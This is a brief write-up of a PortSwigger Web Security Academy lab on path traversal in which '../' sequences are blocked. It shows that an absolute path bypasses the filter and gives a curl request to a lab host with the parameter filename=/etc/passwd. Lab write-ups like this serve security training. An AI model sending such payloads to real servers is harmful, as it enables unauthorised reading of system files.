---
title: "Absolute Path Traversal with Blocked Traversal Sequences | PortSwigger"
description: >-
  Path Traversal with Absolute Path Bypass When Sequences Are Blocked notes for
  PortSwigger Web Security Academy labs, including exploitation workflow,
  payload testing, Burp Suite validation, and remedi
icon: folder-tree
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Path Traversal with Absolute Path Bypass When Sequences Are Blocked

### File Path Traversal, Traversal Sequences Blocked with Absolute Path Bypass

The application blocks the crossover sequences (`../`), but treats the filename provided as relating to a default work directory.

To resolve the lab, simply recover the contents of the **/etc/passwd** file.

As the crossing sequences are filtered, the mechanism can be bypassed by directly indicating an absolute path:

```bash
/etc/passwd
```

Example with **curl**:

{% code overflow="wrap" %}
```bash
curl 'https://0ac400440477a34780513f2a000f00a1.web-security-academy.net/image?filename=/etc/passwd'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (251).png" alt=""><figcaption></figcaption></figure>
